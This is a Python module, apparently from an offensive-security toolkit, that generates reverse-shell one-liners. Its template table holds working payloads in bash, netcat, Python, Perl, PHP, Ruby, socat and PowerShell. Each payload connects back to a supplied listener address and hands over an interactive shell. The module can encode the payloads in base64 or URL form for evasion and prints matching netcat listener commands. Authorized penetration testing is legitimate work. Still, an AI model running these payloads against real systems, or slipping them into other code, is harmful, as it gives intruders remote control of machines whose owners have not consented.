"""revshell - generate reverse-shell one-liners for authorized testing."""
from __future__ import annotations

import argparse
import base64 as b64
import urllib.parse
from typing import Dict

from .core import C, good, info, warn

# {ip}/{port} get filled in. Keep these readable; they're the usual suspects.
TEMPLATES: Dict[str, str] = {
    "bash":       "bash -i >& /dev/tcp/{ip}/{port} 0>&1",
    "bash-udp":   "bash -i >& /dev/udp/{ip}/{port} 0>&1",
    "sh":         "sh -i >& /dev/tcp/{ip}/{port} 0>&1",
    "nc":         "nc {ip} {port} -e /bin/sh",
    "nc-mkfifo":  "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f",
    "ncat":       "ncat {ip} {port} -e /bin/bash",
    "python3":    "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'",
    "perl":       "perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
    "php":        "php -r '$s=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "ruby":       "ruby -rsocket -e'f=TCPSocket.open(\"{ip}\",{port}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
    "socat":      "socat TCP:{ip}:{port} EXEC:/bin/sh,pty,stderr,setsid,sigint,sane",
    "powershell": "powershell -nop -c \"$c=New-Object System.Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($s2);$s.Write($sb,0,$sb.Length);$s.Flush()}\"",
}

LISTENERS = {
    "nc":    "nc -lvnp {port}",
    "ncat":  "ncat -lvnp {port}",
    "socat": "socat -d -d TCP-LISTEN:{port},reuseaddr,fork STDOUT",
}


def generate(shell: str, ip: str, port: int) -> str:
    if shell not in TEMPLATES:
        raise KeyError(shell)
    # .replace, not .format: payloads are full of literal shell/PowerShell braces.
    return TEMPLATES[shell].replace("{ip}", ip).replace("{port}", str(port))


def encode(payload: str, how: str) -> str:
    if how == "b64":
        return b64.b64encode(payload.encode()).decode()
    if how == "url":
        return urllib.parse.quote(payload, safe="")
    if how == "powershell-b64":
        # UTF-16LE, as -EncodedCommand expects
        return b64.b64encode(payload.encode("utf-16-le")).decode()
    raise KeyError(how)


def main(argv=None) -> int:
    p = argparse.ArgumentParser(
        prog="offsec revshell",
        description="Generate reverse-shell one-liners. Authorized use only.")
    p.add_argument("-i", "--ip", help="LHOST (your listener)")
    p.add_argument("-p", "--port", type=int, default=4444, help="LPORT")
    p.add_argument("-s", "--shell", default="bash",
                   help="shell type (see --list). default: bash")
    p.add_argument("--all", action="store_true", help="print every template")
    p.add_argument("--list", action="store_true", help="list available shells")
    p.add_argument("-e", "--encode", choices=["b64", "url", "powershell-b64"],
                   help="encode the payload")
    p.add_argument("-l", "--listener", action="store_true",
                   help="also print a matching listener command")
    args = p.parse_args(argv)

    if args.list:
        info("available shells:")
        for name in TEMPLATES:
            print("   " + C.paint(name, C.CYAN))
        return 0

    if not args.ip:
        p.error("the following argument is required: -i/--ip (unless --list)")

    shells = list(TEMPLATES) if args.all else [args.shell]
    for name in shells:
        try:
            payload = generate(name, args.ip, args.port)
        except KeyError:
            p.error(f"unknown shell {name!r}; try --list")
        if args.encode:
            payload = encode(payload, args.encode)
        good(C.paint(f"[{name}]", C.YELLOW))
        print(payload + "\n")

    if args.listener:
        info("listener:")
        print("   " + LISTENERS["nc"].format(port=args.port))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
